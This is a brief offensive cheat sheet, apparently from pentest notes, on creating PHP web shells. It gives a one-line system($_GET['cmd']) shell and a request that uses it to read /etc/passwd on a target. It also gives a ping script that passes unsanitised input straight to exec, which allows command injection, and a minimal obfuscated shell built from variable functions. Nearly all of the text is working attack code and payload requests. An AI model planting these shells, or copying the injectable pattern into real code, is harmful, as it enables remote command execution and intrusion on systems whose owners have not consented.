** Create PHP Shell that allows command execution through GET request **

- Create PHP file

`sudo vim /var/www/html/test.php`

`<?php system($_GET['cmd']);?>`

Close and save

- Send GET request for /etc/passwd

`http://target-ip/test.php?cmd=cat%20/etc/passwd`

**Create PHP ping scanner**

- Edit the same file

`<?php`

`$ip = $_GET['ip'];`

`exec('ping -c3 ' .$ip, $outcome, $status);`

    `if (0 == $status) {`

         `$status = "alive";`

    `} else {`

         `$status = "dead";`
    `}`

    `echo "The IP address, $ip, is " .$status;`
`?>`

- Send GET request to activate ping scanner

`http://target-ip?ip=ping-ip`

**PHP Shell with minimum letters**

- Edit the same file

`<?php`

`$_ = $_GET['_'];`

`$__ = $_GET['__'];`

`$_($__);`

`?>`